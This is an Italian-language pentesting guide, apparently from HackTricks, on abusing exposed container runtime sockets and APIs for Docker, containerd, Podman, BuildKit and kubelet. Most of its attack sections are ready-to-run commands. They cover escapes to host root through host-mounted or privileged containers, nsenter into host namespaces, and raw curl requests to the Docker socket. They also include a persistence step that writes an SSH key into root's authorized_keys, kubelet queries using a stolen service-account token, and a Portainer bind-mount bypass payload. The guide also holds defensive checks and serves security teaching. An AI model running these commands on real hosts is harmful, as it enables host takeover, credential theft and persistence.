# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Esposizione dell’API runtime e dei demoni

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

Molte compromissioni reali dei container non iniziano affatto con un’evasione dal namespace. Iniziano con l’accesso al piano di controllo del runtime. Se un workload può comunicare con `dockerd`, `containerd`, CRI-O, Podman o kubelet tramite un socket Unix montato o un listener TCP esposto, l’autore dell’attacco potrebbe riuscire a richiedere un nuovo container con privilegi maggiori, montare il filesystem dell’host, unirsi ai namespace dell’host o recuperare informazioni sensibili sul nodo. In questi casi, l’API del runtime è il vero confine di sicurezza e comprometterla equivale, di fatto, a compromettere l’host.

Ecco perché l’esposizione dei socket del runtime dovrebbe essere documentata separatamente dalle protezioni del kernel. Anche un container con seccomp, capacità e confinamento MAC ordinari può essere a una sola chiamata API dalla compromissione dell’host, se al suo interno è montato `/var/run/docker.sock` o `/run/containerd/containerd.sock`. L’isolamento del kernel del container corrente potrebbe funzionare esattamente come previsto, mentre il piano di gestione del runtime rimane completamente esposto.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Modelli di accesso ai demoni

Docker Engine espone tradizionalmente la propria API privilegiata tramite il socket Unix locale `unix:///var/run/docker.sock`. Storicamente è stata esposta anche da remoto tramite listener TCP come `tcp://0.0.0.0:2375` o un listener protetto da TLS sulla porta `2376`. Esporre il demone da remoto senza TLS robusto e autenticazione dei client trasforma di fatto l’API Docker in un’interfaccia root remota.

containerd, CRI-O, Podman e kubelet espongono superfici analoghe ad alto impatto. I nomi e i flussi di lavoro cambiano, ma la logica no. Se l’interfaccia consente a chi la richiama di creare workload, montare percorsi dell’host, recuperare credenziali o modificare container in esecuzione, si tratta di un canale di gestione privilegiato e va trattato come tale.

Un’interfaccia web per la gestione dei container può esporre lo stesso confine senza concedere all’account locale accesso diretto al socket. Ad esempio, [il problema #493 di Portainer](https://github.com/portainer/portainer/issues/493) documentava il ripristino della password dell’amministratore senza autenticazione in una versione legacy 1.11.1. Considera un’interfaccia utente raggiungibile localmente solo come un indizio da approfondire: verifica la build installata e il comportamento di autenticazione, l’effettivo controllo amministrativo e se l’endpoint gestito può creare container con un bind mount scrivibile dell’host. [La documentazione di Portainer](https://docs.portainer.io/admin/environments/add/docker/socket) specifica che la gestione basata su socket richiede l’accesso al socket Docker; un endpoint rootless o limitato riduce l’impatto sull’host. Non dedurre la presenza di una vulnerabilità di autenticazione o l’accesso root all’host basandoti solo sul nome di un processo, una porta o una stringa di versione.

Ecco alcuni percorsi locali comuni da verificare:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Gli stack più datati o specializzati possono esporre anche endpoint come `dockershim.sock`, `frakti.sock` o `rktlet.sock`. Sono meno comuni negli ambienti moderni, ma se li incontri devi trattarli con la stessa cautela, perché rappresentano superfici di controllo del runtime, non normali socket applicativi.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Verifica le forme equivalenti dei mount dell’API Docker nel proxy di gestione

Un’interfaccia di gestione può consentire la creazione di container vietando al contempo i bind mount dell’host. Sia le stringhe `HostConfig.Binds` sia gli oggetti `HostConfig.Mounts` possono richiedere bind mount tramite l’API Docker. Un proxy di Portainer per la creazione di container controllava `Binds`, ma non rilevava le voci `Mounts` con `Type: "bind"`. Un utente autenticato non amministratore con diritti di creazione dei container poteva usare il campo alternativo nonostante la restrizione sui bind mount.<sup>[[3]](#references)[[4]](#references)</sup> Il frammento rilevante del corpo della richiesta è:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Se il proxy interessato accetta la richiesta, il daemon monta la sorgente con i propri privilegi; un mount in lettura-scrittura può esporre al container i file dell’host. Si tratta di una lacuna nell’autorizzazione del proxy, non di accesso non autenticato al daemon Docker. Quando si valuta la restrizione sui bind mount del proxy, verificare entrambe le forme dell’API.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Accesso remoto sicuro

Se un daemon deve essere esposto oltre il socket locale, la connessione va protetta con TLS e, preferibilmente, con autenticazione reciproca, in modo che il daemon verifichi il client e il client verifichi il daemon. La vecchia abitudine di esporre il daemon Docker su HTTP non cifrato per comodità è uno degli errori più pericolosi nell’amministrazione dei container, perché l’API offre funzionalità sufficienti per creare direttamente container privilegiati.

La configurazione storica di Docker era simile a:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Sui sistemi basati su systemd, la comunicazione con il daemon può anche apparire come `fd://`: significa che il processo eredita da systemd un socket già aperto, anziché associarlo direttamente. La lezione importante non riguarda la sintassi esatta, ma le conseguenze per la sicurezza. Dal momento in cui il daemon è in ascolto oltre un socket locale protetto da autorizzazioni rigorose, la sicurezza del trasporto e l’autenticazione del client diventano obbligatorie, non più misure di protezione facoltative.

## <span class="translation-source-anchor" id="abuse"></span>Abuso

Se è presente un socket del runtime, verifica di quale si tratta, se è disponibile un client compatibile e se è possibile accedere tramite HTTP semplice o gRPC:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Questi comandi sono utili perché consentono di distinguere un percorso inesistente da un socket montato ma inaccessibile e da un’API privilegiata attiva. Se il client funziona, la domanda successiva è se l’API possa avviare un nuovo container con un bind mount dell’host o la condivisione dello spazio dei nomi dell’host.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Se non è installato alcun client

L’assenza di `docker`, `podman` o di un’altra CLI intuitiva non significa che il socket sia sicuro. Docker Engine comunica tramite HTTP sul proprio socket Unix e Podman espone sia un’API compatibile con Docker sia un’API nativa di Libpod tramite `podman system service`. Ciò significa che un ambiente minimale con solo `curl` potrebbe comunque bastare per interagire con il daemon:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Per l’esecuzione di codice PHP soggetta alle limitazioni di `open_basedir`, [le connessioni tramite socket Unix costituiscono una via separata](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir) quando il processo PHP dispone delle autorizzazioni del sistema operativo necessarie per connettersi.

Questo è importante durante la fase successiva alla compromissione, perché a volte i difensori rimuovono i normali binari client ma lasciano montato il socket di gestione. Sugli host Podman, ricorda che il percorso di maggior interesse varia tra le distribuzioni rootful e rootless: `unix:///run/podman/podman.sock` per le istanze del servizio rootful e `unix://$XDG_RUNTIME_DIR/podman/podman.sock` per quelle rootless.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Esempio completo: dal socket Docker ai privilegi di root sull’host

Se `docker.sock` è raggiungibile, la classica via di fuga consiste nell’avviare un nuovo container che monta il filesystem root dell’host e quindi eseguire `chroot` al suo interno:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

In questo modo si ottiene l’esecuzione diretta sull’host come root tramite il daemon Docker. L’impatto non si limita alla lettura dei file. Una volta all’interno del nuovo container, l’aggressore può modificare i file dell’host, sottrarre credenziali, installare meccanismi di persistenza o avviare altri workload con privilegi elevati.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Esempio completo: dal socket Docker agli namespace dell’host

Se l’aggressore preferisce accedere agli namespace anziché limitarsi al filesystem:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Questo percorso raggiunge l’host chiedendo al runtime di creare un nuovo container con accesso esplicito agli namespace dell’host, anziché sfruttare quello corrente.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Schema di persistenza tramite socket Docker

Il controllo del runtime può essere usato anche per la persistenza, anziché per una shell monouso. Lo schema generico consiste nel creare un container ausiliario con un mount sull’host, scrivere materiale per l’accesso autorizzato o un hook di avvio nel filesystem montato dell’host, quindi verificare che l’host lo utilizzi.

Esempio schematico:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

La stessa idea può essere applicata a unità systemd, frammenti cron, file di avvio delle applicazioni o chiavi SSH, a seconda di ciò che l’operatore vuole dimostrare. Il punto importante è che la modifica persistente viene effettuata tramite i privilegi del daemon di runtime sul filesystem dell’host, non tramite privilegi aggiuntivi nel container originale.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Pivot tramite l’API Docker grezza

Quando manca la CLI Docker, lo stesso flusso con un container ausiliario e un mount sull’host può essere gestito tramite HTTP sul socket Unix. Il flusso generico è: verificare l’API, creare un container ausiliario con un bind mount sull’host, avviarlo, creare un’istanza exec e avviare tale exec.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

La richiesta finale `/exec/<id>/start` dipende dall’ID exec restituito, ma il punto di sicurezza non dipende dai dettagli esatti della struttura JSON: l’accesso all’API grezza di un daemon Docker con privilegi root è sufficiente per richiedere un workload ausiliario con privilegi maggiori.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Esempio completo: socket containerd

Un socket `containerd` montato è di solito altrettanto pericoloso:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Se è disponibile un client più simile a Docker, `nerdctl` può essere più comodo di `ctr` perché espone flag familiari come `--privileged`, `--pid=host` e `-v`:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Anche in questo caso l’impatto è la compromissione dell’host. Anche in assenza degli strumenti specifici di Docker, un’altra API di runtime può comunque offrire lo stesso potere amministrativo. Sui nodi Kubernetes, anche `crictl` può bastare per la ricognizione e l’interazione con i container, poiché comunica direttamente con l’endpoint CRI.

### <span class="translation-source-anchor" id="buildkit-socket"></span>Socket BuildKit

È facile sottovalutare `buildkitd`, perché spesso lo si considera «solo il backend di build», ma il daemon rimane comunque un piano di controllo privilegiato. Un `buildkitd.sock` raggiungibile può consentire a un aggressore di eseguire passaggi di build arbitrari, ispezionare le capacità dei worker e usare contesti locali dall’ambiente compromesso, oltre a richiedere entitlements pericolosi come `network.host` o `security.insecure`, se il daemon è configurato per consentirli.

Prime interazioni utili:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Se il daemon accetta richieste di build, verifica se sono disponibili entitlements non sicuri:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

L’impatto preciso dipende dalla configurazione del daemon, ma un servizio BuildKit eseguito come root con entitlements permissivi non è una comodità innocua per gli sviluppatori. Consideralo un’altra superficie amministrativa di alto valore, soprattutto sui runner CI e sui nodi di build condivisi.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>API Kubelet su TCP

Il kubelet non è un runtime per container, ma fa comunque parte del piano di gestione del nodo e spesso rientra nelle stesse valutazioni del confine di fiducia. Se la porta sicura del kubelet `10250` è raggiungibile dal workload, oppure se vengono esposte credenziali del nodo, kubeconfig o autorizzazioni proxy, l’autore dell’attacco potrebbe enumerare i Pod, recuperare i log, oppure eseguire comandi nei container locali al nodo senza mai passare dal percorso di ammissione dell’API server di Kubernetes.

Inizia con una ricognizione rapida:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Se il percorso proxy del kubelet o dell’API server autorizza `exec`, un client compatibile con WebSocket può trasformarlo in esecuzione di codice in altri container sul nodo. Ecco anche perché `nodes/proxy` con la sola autorizzazione `get` è più pericoloso di quanto sembri: la richiesta può comunque raggiungere endpoint del kubelet che eseguono comandi, e queste interazioni dirette con il kubelet non compaiono nei normali log di audit di Kubernetes.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Controlli

Lo scopo di questi controlli è stabilire se il container può raggiungere un piano di gestione che avrebbe dovuto restare fuori dal confine di fiducia.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Cosa è interessante in questo caso:

- Un socket runtime montato costituisce di solito un accesso amministrativo diretto, non una semplice divulgazione di informazioni.
- Un listener TCP sulla porta `2375` senza TLS va considerato una condizione di compromissione remota.
- Variabili d’ambiente come `DOCKER_HOST` spesso rivelano che il workload è stato progettato intenzionalmente per comunicare con il runtime host.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Impostazioni predefinite dei runtime

| Runtime / piattaforma | Stato predefinito | Comportamento predefinito | Indebolimenti manuali comuni |
| --- | --- | --- | --- |
| Docker Engine | Per impostazione predefinita, socket Unix locale | `dockerd` è in ascolto sul socket locale e il daemon è solitamente eseguito con privilegi di root | montaggio di `/var/run/docker.sock`, esposizione di `tcp://...:2375`, TLS debole o assente su `2376` |
| Podman | Per impostazione predefinita, CLI senza daemon | Per l'uso locale ordinario non è necessario alcun daemon privilegiato di lunga durata; i socket API possono comunque essere esposti quando è abilitato `podman system service` | esporre `podman.sock`, eseguire il servizio su larga scala, uso delle API come root |
| containerd | Socket locale privilegiato | API amministrativa esposta tramite il socket locale e solitamente utilizzata da strumenti di livello superiore | montare `containerd.sock`, accesso esteso a `ctr` o `nerdctl`, esporre namespace privilegiati |
| CRI-O | Socket locale privilegiato | L'endpoint CRI è destinato a componenti attendibili locali al nodo | montare `crio.sock`, esporre l'endpoint CRI a workload non attendibili |
| Kubelet di Kubernetes | API di gestione locale al nodo | Il kubelet non dovrebbe essere ampiamente raggiungibile dai Pod; l'accesso può esporre lo stato dei pod, le credenziali e le funzionalità di esecuzione, a seconda dell'autenticazione e dell'autorizzazione | montare i socket o i certificati del kubelet, autenticazione debole del kubelet, rete host insieme a un endpoint del kubelet raggiungibile |



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Sfruttamento del socket di containerd, parte 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Rischi di aggiramento dell'API Server di Kubernetes](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Avviso di Portainer - Aggiramento della restrizione sul bind mount tramite HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Sicurezza della virtualizzazione: casi di ransomware su ESXi e Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
